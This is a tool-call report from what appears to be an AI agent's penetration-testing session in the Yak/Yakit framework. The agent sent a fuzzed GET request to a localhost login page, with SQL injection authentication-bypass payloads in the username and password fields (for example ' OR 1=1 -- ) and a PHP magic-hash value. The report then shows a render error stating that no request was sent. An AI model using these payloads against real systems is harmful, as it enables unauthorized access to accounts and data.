# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mr4GzvGt4kCwIDwiq0rrWzCunR
- **Identifier**: test_varied_bypass_payloads

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 10
method: GET
query:
    password: '{{params(pw)}}'
    username: '{{params(user)}}'
redirect-times: 3
runtime_id: 3dd7fbb4-77dc-4cae-87ce-02e5ac8cbea7
timeout: 10
url: http://127.0.0.1:32853/index.php
variables:
    pw:
        - x
        - "240610708"
        - "240610708"
        - "240610708"
        - anything' or '1'='1
        - ''' OR 1=1 -- '
        - 1" or "1"="1
    user:
        - admin' or '1'='1
        - 'admin'' -- '
        - 'admin'' -- '
        - ''' or 1=1 -- '
        - admin
        - admin
        - admin
``````````

## Execution Result Preview

``````````
OBSERVATIONS:
exec yakc with code failed: Panic Stack:
__yak_main__
505 |     if fuzztag {
 506 |         rows, renderErr = fuzz.RenderHTTPFields(fields, variables, maxRequests, requestCtx)
 507 |         if renderErr != nil {
 508 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 509 |         }
 510 |     }
 511 |     for _, row := range rows {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 10. max-requests=10; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.[error] exec yakc with code failed: Panic Stack:
__yak_main__
505 |     if fuzztag {
 506 |         rows, renderErr = fuzz.RenderHTTPFields(fields, variables, maxRequests, requestCtx)
 507 |         if renderErr != nil {
 508 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 509 |         }
 510 |     }
 511 |     for _, row := range rows {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 10. max-requests=10; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1467_session_20261204_3dd7f/task_react-http12700132853the_main_goal_o-3Mr4CLua/tool_calls/3_do_http_request_test_varied_bypass_payloads/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1467_session_20261204_3dd7f/task_react-http12700132853the_main_goal_o-3Mr4CLua/tool_calls/3_do_http_request_test_varied_bypass_payloads/result.txt
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1467_session_20261204_3dd7f/task_react-http12700132853the_main_goal_o-3Mr4CLua/tool_calls/3_do_http_request_test_varied_bypass_payloads/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1467_session_20261204_3dd7f/task_react-http12700132853the_main_goal_o-3Mr4CLua/tool_calls/3_do_http_request_test_varied_bypass_payloads/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1467_session_20261204_3dd7f/task_react-http12700132853the_main_goal_o-3Mr4CLua/tool_calls/3_do_http_request_test_varied_bypass_payloads/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1467_session_20261204_3dd7f/task_react-http12700132853the_main_goal_o-3Mr4CLua/tool_calls/3_do_http_request_test_varied_bypass_payloads/result.txt)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1467_session_20261204_3dd7f/task_react-http12700132853the_main_goal_o-3Mr4CLua/tool_calls/3_do_http_request_test_varied_bypass_payloads/manifest.json)
